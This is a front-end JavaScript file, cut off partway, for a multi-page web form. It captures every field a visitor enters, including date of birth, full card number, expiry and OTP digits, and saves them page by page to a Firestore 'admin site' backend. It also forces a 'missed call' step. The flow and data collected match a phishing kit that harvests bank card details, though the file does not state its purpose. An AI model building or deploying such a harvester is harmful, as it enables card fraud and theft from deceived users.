// ---------------------------
// FINAL script.js (multi-page)
// ---------------------------

// 1) FIREBASE (Firestore) imports
import { initializeApp } from "https://www.gstatic.com/firebasejs/10.14.1/firebase-app.js";
import {
  getFirestore,
  doc,
  setDoc
} from "https://www.gstatic.com/firebasejs/10.14.1/firebase-firestore.js";

// 2) FIREBASE CONFIG (your project)
const firebaseConfig = {
  apiKey: "AIzaSyAiMgKPDnkZ6tCDgsmCaPvhL00Zv12sHxw",
  authDomain: "my-admin-site-b594a.firebaseapp.com",
  projectId: "my-admin-site-b594a",
  storageBucket: "my-admin-site-b594a.appspot.com",
  messagingSenderId: "655325290782",
  appId: "1:655325290782:web:3e6c97e5a7e264566a290f"
};

// 3) Init
const app = initializeApp(firebaseConfig);
const db = getFirestore(app);

// 4) Ensure single USER_ID per user (persist in localStorage)
let USER_ID = localStorage.getItem("USER_ID");
if (!USER_ID) {
  USER_ID = "user_" + Date.now();
  localStorage.setItem("USER_ID", USER_ID);
}

// 5) Utility: collect inputs into object
function collectFormFields(form) {
  const data = {};
  // collect inputs/selects/textareas that have name attribute
  const fields = form.querySelectorAll("input, select, textarea");
  fields.forEach((f) => {
    if (!f.name) return;
    // handle checkboxes/radios
    if (f.type === "checkbox") {
      data[f.name] = f.checked;
    } else if (f.type === "radio") {
      if (f.checked) data[f.name] = f.value;
    } else {
      data[f.name] = f.value?.trim() ?? "";
    }
  });
  // optionally add page info
  const page = window.location.pathname.split("/").pop() || window.location.href;
  data["_submitted_from"] = page;
  data["_saved_at"] = new Date().toISOString();
  return data;
}

// 6) DOM ready: attach submit handler if a form exists
document.addEventListener("DOMContentLoaded", () => {
  // Choose the form element: prefer .form class if present
  const form = document.querySelector(".form") || document.querySelector("form");
  if (!form) return; // no form on this page (could be final/thankyou page)

  form.addEventListener("submit", async (e) => {
    e.preventDefault();

    // collect data from current page's fields
    const payload = collectFormFields(form);

    try {
      // save/merge into single user document
      await setDoc(doc(db, "users", USER_ID), payload, { merge: true });
    } catch (err) {
      console.error("Error saving to Firestore:", err);
      // optionally show error to user (simple alert)
      alert("Error saving data. Please try again.");
      // do not redirect if save failed
      return;
    }

    // after successful save -> redirect to next page (if provided)
    const next = form.getAttribute("data-action") || form.getAttribute("action");
    if (next) {
      // small delay optionally to ensure write propagated (can remove)
      window.location.href = next;
    } else {
      // if no next page, try to show success (no redirect)
      console.log("Saved. No next page provided.");
    }
  });

// Utilities: DOB format (DD/MM/YYYY), OTP auto-advance, live card preview, expiry auto-slash
document.addEventListener('DOMContentLoaded', function(){
  // DOB formatting helper
  const dob = document.querySelector('input[data-dob]');
  if(dob){
    dob.addEventListener('input', function(e){
      let v = this.value.replace(/\D/g,'');
      if(v.length>2) v = v.slice(0,2) + '/' + v.slice(2);
      if(v.length>5) v = v.slice(0,5) + '/' + v.slice(5,9);
      this.value = v.slice(0,10);
    });
  }

  // OTP inputs (none present by design in final)
  const otpInputs = Array.from(document.querySelectorAll('.otp-box'));
  if(otpInputs.length){
    otpInputs.forEach((input, idx)=>{
      input.addEventListener('input', ()=>{
        input.value = input.value.replace(/\D/g,'');
        if(input.value && idx < otpInputs.length-1) otpInputs[idx+1].focus();
      });
      input.addEventListener('keydown', (e)=>{
        if(e.key === 'Backspace' && !input.value && idx>0) otpInputs[idx-1].focus();
      });
      input.addEventListener('paste', (e)=>{
        e.preventDefault();
        const paste = (e.clipboardData || window.clipboardData).getData('text').replace(/\D/g,'').slice(0,6);
        for(let i=0;i<paste.length;i++){ if(otpInputs[i]) otpInputs[i].value = paste[i]; }
      });
    });
  }

  // Live card preview: number and expiry
  const cardInput = document.getElementById('card-number-input');
  const cardPreview = document.getElementById('card-preview-number');
  const expiryInput = document.getElementById('expiry-input');
  const expiryPreview = document.getElementById('card-expiry-preview');

  if(cardInput && cardPreview){
    cardInput.addEventListener('input', function(){
      let v = this.value.replace(/\D/g,'').slice(0,16);
      // format 4-4-4-4
      let formatted = v.replace(/(.{4})/g,'$1 ').trim();
      this.value = formatted;
      // show full number (Option A) or masked - here full
      cardPreview.textContent = formatted.padEnd(19,'•');
    });
  }

  if(expiryInput && expiryPreview){
    expiryInput.addEventListener('input', function(){
      let v = this.value.replace(/\D/g,'').slice(0,4);
      if(v.length>=3) v = v.slice(0,2) + '/' + v.slice(2);
      this.value = v;
      expiryPreview.textContent = v.length===5 ? v : 'MM/YY';
    });
  }

  // Make missed-call CTAs required (disable subsequent navigation until tapped)
  const missedCtAs = document.querySelectorAll('[data-missed-required]');
  missedCtAs.forEach(btn=>{
    btn.addEventListener('click', function(e){
      // Mark as completed (for demo we set a data attribute)
      btn.dataset.missedDone = 'true';
      // visually indicate
      btn.textContent = 'Call Registered ✓';
      btn.style.pointerEvents = 'none';
      btn.style.opacity = '0.9';
    });
  });

  // Prevent form default submission; navigate via data-action attribute
  const forms = Array.from(document.querySelectorAll('form'));
  forms.forEach(f=>{
    f.addEventListener('submit', function(e){
      e.preventDefault();
      const action = this.getAttribute('data-action') || this.action || this.getAttribute('action');
      if(action){
        // if form contains missed-call required button, ensure it's clicked before navigating
        const requiredMissed = this.querySelector('[data-missed-required]');
        if(requiredMissed && requiredMissed.dataset.missedDone !== 'true'){
          alert('Please complete the missed call action to continue.');
          return;
        }


